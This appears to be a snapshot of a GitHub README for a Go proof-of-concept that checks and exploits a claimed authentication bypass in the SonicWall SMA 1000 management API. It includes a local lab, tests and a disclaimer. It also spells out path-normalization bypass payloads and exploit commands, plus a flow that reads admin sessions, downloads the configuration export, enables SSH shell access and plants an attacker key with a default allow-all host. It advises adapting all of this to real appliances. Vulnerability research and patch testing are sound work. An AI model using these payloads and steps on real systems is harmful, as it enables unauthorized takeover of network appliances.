# Snapshot locale PoC · Keller-EC/NullConsole

- URL originale: https://github.com/Keller-EC/NullConsole
- Preso il: 2026-12-30
- Tipo: README / metadati (repository oltre il limite ZIP locale)

## README

# CVE-2026-152654 - NullConsole

> ## Disclaimer
>
> **FOR AUTHORIZED TESTING ONLY!**
>
> **For educational purposes and authorized security testing only.** Use these
> materials only against systems you own or have explicit written permission to
> test. Unauthorized access, disruption, and any unlawful use are prohibited; the
> author does not endorse such actions and accepts no liability for damage
> resulting from use of these materials. Everything is provided "as is", without
> warranties. By using this repository you accept full responsibility for your
> actions and compliance with applicable law.
>
> The lab runs locally only and binds to `127.0.0.1`; do not expose it to
> untrusted networks.

Single-file Go checker and exploiter for CVE-2026-152654, the authentication
bypass in the SonicWall SMA 1000 Series management console REST API
(SNWLID-2026-0024). It works on one target per invocation and uses only the
standard library.

- **check** (default) - sends one unauthenticated request to the canonical
  `/Console/SystemStatus` endpoint as a baseline, then probes alternate request
  paths that miss the 12.4.x auth filter while resolving to the same REST
  resource. Read-only: nothing is changed.
- **exploit** - uses the working alternate path to read protected management
  resources (`SystemStatus`, `SSH`, `UserSessions`, `Troubleshooting/Routes`)
  without credentials. Optionally downloads the configuration export
  (`-export FILE`) and optionally enables SSH, adds one allowed host and one
  authorized public key through `PUT /Console/SSH` +
  `POST /Console/PendingChanges/Apply`, then verifies the applied policy
  (`-ssh-key FILE`).

This repository contains the PoC, a Docker Compose lab with vulnerable and
patched behaviour, and end-to-end tests proving the bypass works on the
vulnerable lab and fails on the patched one.

## Research notes (2026-12-29)

Vendor and authoritative sources:

- **Advisory:** SonicWall PSIRT SNWLID-2026-0024, published 2026-12-17.
- **CVE:** CVE-2026-152654, CVSS 3.0/3.1 9.8, CWE-288 (authentication bypass
  using an alternate path or channel). Credited to Vlad Stolyarov, Defense
  Threats at Anthropic.
- **Affected:** SMA 1000 models 6210, 7210 and 8200v on firmware
  `12.4.3-03670 (platform-hotfix)` and older 12.4.x builds.
- **Fixed:** `12.4.3-04052 (platform-hotfix)` and later. The hotfix tech note
  lists the fix as `SMA1000-10328 [Vulnerability] Management API authentication
  bypass vulnerability`. The 12.5.x line, SMA 100 Series and SSL-VPN on
  SonicWall firewalls are not affected.
- **Exploitation:** SonicWall reported suspected exploitation attempts; CISA
  added CVE-2026-152654 to KEV on 2026-12-28 (due 2026-12-31, forensic triage
  required).
- **Impact per advisory:** reach the management interface on TCP 8443, read the
  appliance configuration and change security-relevant settings without
  authentication; where SSH on TCP 22 is reachable, alter SSH settings and
  authorized keys to take control of the underlying operating system.

Public code survey:

- **Before this repository**, GitHub code/repository search, grep.app, Sploitus
  and package feeds found **no third-party public PoC or working exploit** for
  CVE-2026-152654 as of 2026-12-29. Only metadata/analysis repositories existed
  (for example `0x45dd/CVE-2026-152654`, which contains a summary README and no
  exploit code). NullConsole itself is now the public PoC for this CVE.
- No Metasploit module, Nuclei template or Exploit-DB entry was found.
- SonicWall did not publish the vulnerable URI, request format or patch diff.
  CWE-288 describes the class: an alternate path reaches protected management
  operations without passing the administrator authentication gate.

Public API surface documented by SonicWall:

- The management console REST API is served on TCP 8443 under `/Console`; the
  pre-configuration API lives under `/Setup`.
- SonicWall's API documentation KB lists real `/Console/...` resources:
  `SystemStatus`, `UserSessions`, `Extensions`, `Licensing/FeatureLicenses`,
  `Agents/ConnectTunnel/Branding`, `ICMP`, `Troubleshooting/*`, `Export`,
  `Import`, `PendingChanges/Apply`, `Update`, `Rollback`, `Restart` and `SSH`.
- Authentication uses HTTP Basic (`local\admin:...`) or, from 12.4.2, the
  `X-API-Key` header. If both are sent, `X-API-Key` takes precedence.

### What the PoC models

Because the exact real-world URI is unpublished, NullConsole models the CWE-288
class the advisory describes: a **filter / router path-normalization split**.
The 12.4.3-03670 authorization filter matches the raw request path against the
protected `/Console/*` prefix, while the REST router resolves the path after
percent-decoding, stripping matrix parameters (`;...`) per segment and cleaning
dot segments. An alternate path such as:

```text
/.;/Console/SystemStatus
/x/..;/Console/SystemStatus
/Console;nullconsole/SystemStatus
//Console/SystemStatus
/Console%2fSystemStatus
```

does not match the raw filter prefix but resolves to `/Console/SystemStatus`.
The 12.4.3-04052 fix canonicalizes the path before the auth decision, so the
same requests return HTTP 401.

The lab in `lab/main.go` reproduces that split on HTTPS and implements the
documented management API endpoints above. **It is a behavioural model, not
SonicWall firmware.** On a real appliance, start with `check` and pin a matching
form with `-variant`; if the target's routing differs, the alternate-path
candidate list is the first thing to adjust.

## Requirements

- Docker with Docker Compose
- Go 1.22+ (standard library only, no third-party modules)
- Python 3.8+ for the test suite (standard library only)
- Internet access on first run to pull the `golang:1.27-alpine` and
  `alpine:3.20` base images

## Quick start

```bash
docker compose up -d --build --force-recreate
go build -o nullconsole .

./nullconsole check   -t https://127.0.0.1:18200
./nullconsole exploit -t https://127.0.0.1:18200
./nullconsole exploit -t https://127.0.0.1:18200 -export sma-config.aea
./nullconsole exploit -t https://127.0.0.1:18200 -ssh-key id_ed25519.pub -allow-host 203.0.113.10/32
```

On Windows use `nullconsole.exe` and PowerShell; the arguments are identical.

### Running services

| Service | Build | Local URL | Role |
|---|---|---|---|
| `vuln` | `./lab` | `https://127.0.0.1:18200` | Emulates `12.4.3-03670`: raw-path auth filter, canonical REST router |
| `patched` | `./lab` | `https://127.0.0.1:18201` | Emulates `12.4.3-04052`: canonical-path auth filter, alternate path returns HTTP 401 |

Both containers generate an in-memory self-signed TLS certificate at startup
(CN `sma8200v-lab`, SAN `127.0.0.1`/`localhost`) and send `Server: SMA/12.4`.

Authentication accepted by the lab:

- Basic: `local\admin` / `LabPassw0rd!`
- `X-API-Key: 9fc53abb-0041-47eb-afc4-9ed08e23ff2f` (the example value from
  SonicWall's admin guide, reused only as the lab key)

### Vulnerable lab (`:18200`)

```text
[*] check mode  target=127.0.0.1:18200  timeout=15s  retries=2
[+] 127.0.0.1:18200        VULNERABLE  variant=semicolon-dot  firmware=12.4.3-03670  model="SMA 8200v"
      bypass /.;/Console/SystemStatus (baseline HTTP 401)

[*] exploit mode  target=127.0.0.1:18200  timeout=15s  retries=2
[+] 127.0.0.1:18200        EXPLOITED  variant=semicolon-dot  firmware=12.4.3-03670  model="SMA 8200v"
      bypass /.;/Console/SystemStatus (baseline HTTP 401)
      read: SystemStatus=true SSH=true UserSessions=true Routes=true
      SSH initial: enabled=false allowedHosts=[] authorizedKeys=0
```

With `-export` and `-ssh-key`:

```text
[+] 127.0.0.1:18200        EXPLOITED  variant=semicolon-dot  firmware=12.4.3-03670  model="SMA 8200v"
      bypass /.;/Console/SystemStatus (baseline HTTP 401)
      read: SystemStatus=true SSH=true UserSessions=true Routes=true
      SSH initial: enabled=false allowedHosts=[] authorizedKeys=0
      export: 250 bytes -> sma-config.aea
      write: config=true apply=true enabled=true keys=1 keyAdded=true
```

### Patched lab (`:18201`)

Same commands with `https://127.0.0.1:18201`:

```text
[*] check mode  target=127.0.0.1:18201  timeout=15s  retries=2
[-] 127.0.0.1:18201        NOT_VULNERABLE
      detail: baseline /Console/SystemStatus HTTP 401; 5 alternate paths rejected
```

## Tests on both labs

`tests/test_versions.py` starts the compose lab (`up -d --build
--force-recreate`), waits for both containers, builds the PoC, and checks:

| Test | Expected |
|---|---|
| Direct `/Console/SystemStatus` on both labs | HTTP 401; vuln alternate path HTTP 200, patched alternate path HTTP 401 |
| `check` on `:18200` | `VULNERABLE`, `baseline_http: 401`, firmware `12.4.3-03670` |
| `exploit` on `:18200` | `EXPLOITED`, reads SystemStatus/SSH/UserSessions/Routes |
| `exploit -export file` on `:18200` | `EXPLOITED`, file starts with the lab `.aea` marker, size matches |
| `exploit -ssh-key key -allow-host 203.0.113.10/32` on `:18200` | `EXPLOITED`, SSH enabled, host and key applied; verified independently through `GET /.;/Console/SSH` |
| `check` on `:18201` | `NOT_VULNERABLE` |
| `exploit -export` on `:18201` | `NOT_VULNERABLE`, no export file written |
| `check -variant semicolon-dot` on `:18201` | `NOT_VULNERABLE`, detail reports variant HTTP 401 |

```powershell
python -m unittest tests.test_versions -v
```

```bash
python3 -m unittest tests.test_versions -v
```

The suite leaves the containers running for manual inspection.

## Usage

```text
nullconsole check   [options] -t TARGET
nullconsole exploit [options] -t TARGET [-export FILE] [-ssh-key FILE [-allow-host CIDR]]
nullconsole [options] -t TARGET
```

`-t` / `-target` accepts one target per invocation:

```text
192.0.2.10:8443
192.0.2.10
sma.example.com
https://sma.example.com:8443
[2001:db8::1]:8443
```

Defaults:

- Port `8443`.
- Scheme `https` for all ports except `80` (`http`).
- Timeout `15` seconds, `2` retries on transport errors.

## Options

| Option | Default | Description |
|---|---|---|
| `-t`, `-target` | - | Single target: IP, IP:PORT, host:port, URL or [IPv6]:port |
| `-p`, `-port` | `8443` | Default port when omitted |
| `-s`, `-scheme` | `auto` | `auto`, `http`, `https`; overrides the scheme of URL targets |
| `-timeout` | `15` | Per-request timeout, seconds |
| `-retries` | `2` | Attempts per request on transport errors, `1..10` |
| `-no-color` | off | Disable ANSI colors (also honors `NO_COLOR`) |
| `-o`, `-output` | - | Write the result to a readable text file |
| `-debug` | off | Print requests, HTTP codes and transport errors to stderr |
| `-variant` | `auto` | Force one bypass variant instead of trying all |
| `-export` | - | Exploit: save the `/Console/Export` `.aea` blob to FILE |
| `-ssh-key` | - | Exploit: add this one public key file through `/Console/SSH` |
| `-allow-host` | `0.0.0.0/0` | Exploit with `-ssh-key`: allowed SSH source IP/CIDR added to the policy |

## Check mode

Check is read-only. It sends:

1. One unauthenticated `GET /Console/SystemStatus` (canonical baseline) and
   records the HTTP code.
2. For each alternate-path variant (or the one pinned by `-variant`), one
   unauthenticated `GET` to the same resource through the alternate path.

A variant is confirmed when it returns HTTP 200 and the body parses as a
`SystemStatus` JSON object (requires at least one of model/firmware/hostname).
The canonical path is not modified, exported or written.

| Variant ID | Request path for `/Console/SystemStatus` | Mechanism |
|---|---|---|
| `semicolon-dot` | `/.;/Console/SystemStatus` | `.;` prefix stripped by router, filter sees a non-`/Console` path |
| `semicolon-traversal` | `/x/..;/Console/SystemStatus` | `..;` cleaned to `..`, resolves back into `/Console` |
| `semicolon-console` | `/Console;nullconsole/SystemStatus` | matrix parameter on `Console` segment |
| `double-slash` | `//Console/SystemStatus` | repeated slash collapsed by router |
| `encoded-slash` | `/Console%2fSystemStatus` | percent-decoded slash after the filter check |

| Status | Meaning |
|---|---|
| `VULNERABLE` | Canonical path denied (or direct open) and one alternate path returned valid SystemStatus JSON |
| `NOT_VULNERABLE` | Target answered but no alternate path returned protected JSON |
| `ERROR` | Target unreachable, TLS or timeout error |

If the canonical path itself returns 200 with valid SystemStatus JSON, check
reports `VULNERABLE` with `variant: direct` (the API is open without
authentication).

## Exploit mode

Exploit first runs the same discovery. On success it uses the working variant
for every following request:

1. `GET /Console/SystemStatus` - confirms the bypass and records model,
   firmware, hostname and serial.
2. `GET /Console/SSH` - reads the SSH policy (`enabled`, `allowedHosts`,
   `authorizedKeys`, `shellAccess`).
3. `GET /Console/UserSessions` - reads active administrator sessions.
4. `GET /Console/Troubleshooting/Routes` - reads the routing table.
5. `GET /Console/Export` (with `-export FILE`) - downloads the configuration
   export through the bypass and writes it with mode `0600`.
6. With `-ssh-key FILE`:
   - reads the current SSH policy again;
   - sets `enabled=true` and `shellAccess=true`;
   - appends `-allow-host` to `allowedHosts` (if not already present);
   - appends the public key to `authorizedKeys`;
   - sends `PUT /Console/SSH` with the updated JSON (HTTP 2xx expected);
   - sends `POST /Console/PendingChanges/Apply` (HTTP 2xx, or HTTP 500 whose
     body references `PendingChanges`, is treated as accepted);
   - re-reads `GET /Console/SSH` and verifies `enabled=true` and the key is
     present in `authorizedKeys`.

Without `-ssh-key`, exploit performs **no writes**. With `-ssh-key`, the tool
changes appliance SSH settings; save the previous policy from the report before
running it against anything you care about.

| Status | Meaning |
|---|---|
| `EXPLOITED` | Bypass confirmed and all requested reads/writes succeeded |
| `PARTIAL` | Bypass confirmed, but a requested read/write/verify step failed; `detail` names it |
| `NOT_VULNERABLE` | No alternate path returned protected JSON |
| `ERROR` | Network, TLS or timeout error before any HTTP response |

## Output

Console output has the banner, one result line, the bypass path, a read/write
summary, and details. `-o FILE` writes the same result as readable text:

```text
target:            192.0.2.10:8443
mode:              exploit
status:            EXPLOITED
variant:           semicolon-dot
bypass_path:       /.;/Console/SystemStatus
baseline_http:     401
model:             SMA 8200v
firmware:          12.4.3-03670
hostname:          sma8200v-lab
serial:            LAB8200V00001
system_status:     {"apiVersion":"12.4",...}
ssh_read:          true
ssh_enabled:       false
ssh_authorized_keys: 0
sessions_read:     true
routes_read:       true
export_file:       sma-config.aea
export_bytes:      250
ssh_config_written: true
pending_applied:   true
ssh_after_enabled: true
ssh_after_keys:    1
ssh_key_added:     true
elapsed_ms:        13
```

Exit codes: `0` - run completed or help printed; `2` - invalid arguments, bad
target, bad key/host file, or output file error.

## Notes and limitations

- One target per invocation; CIDR, wildcard and IP-range targets are rejected.
- The vendor did not publish the exact vulnerable URI. The alternate-path
  variants model the CWE-288 filter/router split reproduced in the lab; pin the
  matching one with `-variant` on a real target.
- The SSH JSON schema in the lab (`enabled`, `allowedHosts`, `authorizedKeys`,
  `shellAccess`) is modelled from the documented AMC SSH settings. On a real
  12.4 appliance, inspect the unauthenticated `GET /Console/SSH` JSON first and
  adjust field names if the firmware uses a different layout.
- Real SMA `Console/Export` files are `.aea` configuration archives that
  SonicWall documents as not extractable to readable configuration. The tool
  saves the blob as-is; the lab's `.aea` contains a synthetic readable payload
  for test verification only.
- TLS certificate verification is disabled (management consoles use
  self-signed certificates); TLS 1.0+ and legacy cipher suites are enabled for
  older firmware.
- The lab is a behavioural model, not real SonicWall firmware. It does not
  implement `/Setup`, configuration import, firmware update, CMS or WorkPlace.
- `-ssh-key` modifies appliance state. Do not run it without a saved policy and
  permission; a successful key add gives SSH access to the appliance OS if SSH
  is reachable and the key is accepted.
- `-retries` retries transport errors only; HTTP error responses are not
  retried.

## Cleanup

```bash
docker compose down -v --remove-orphans
```

Removes both containers and the compose network. Images stay cached until
removed manually:

```bash
docker image rm nullconsole-vuln nullconsole-patched
```

## Files

```text
NullConsole/
  README.md
  LICENSE                   # MIT
  go.mod
  main.go                   # PoC: check / exploit / -export / -ssh-key
  docker-compose.yml        # vuln (:18200) + patched (:18201)
  lab/
    Dockerfile              # builds the HTTPS management API lab
    main.go                 # SMA1000 AMC REST API emulation (vuln/patched)
  tests/
    __init__.py
    test_versions.py        # vulnerable vs patched end-to-end tests
```

## License

MIT - see [LICENSE](LICENSE).

## References and credits

- SonicWall PSIRT advisory SNWLID-2026-0024:
  https://psirt.global.sonicwall.com/vuln-detail/SNWLID-2026-0024
- CVE record: https://www.cve.org/CVERecord?id=CVE-2026-152654
- NVD entry: https://nvd.nist.gov/vuln/detail/CVE-2026-152654
- SonicWall product notice:
  https://www.sonicwall.com/support/notices/product-notice-sma-1000-series-12-4-3-firmware-affected-by-vulnerability/kA1VN000002vTyb0AE
- SonicWall hotfix tech note 12.4.3-04052:
  https://software.sonicwall.com/PFORMSMAHOTFIX/Documentation/TechNotepform-hotfix-12.4.3-04052.txt
- SonicWall SMA 12.4 Administration Guide (API keys, SSH, API endpoints):
  https://assets-cms.sonicwall.com/technical-documentation/pdf/sma_1000-12-4-admin_guide/sma_1000-12-4-admin_guide.pdf
- SonicWall KB "Secure Mobile Access API Documentation":
  https://www.sonicwall.com/support/knowledge-base/secure-mobile-access-api-documentation/kA1VN0000000NG80AM
- CISA KEV catalog entry (added 2026-12-28):
  https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2026-152654
- Public metadata repository surveyed (no exploit code):
  https://github.com/0x45dd/CVE-2026-152654
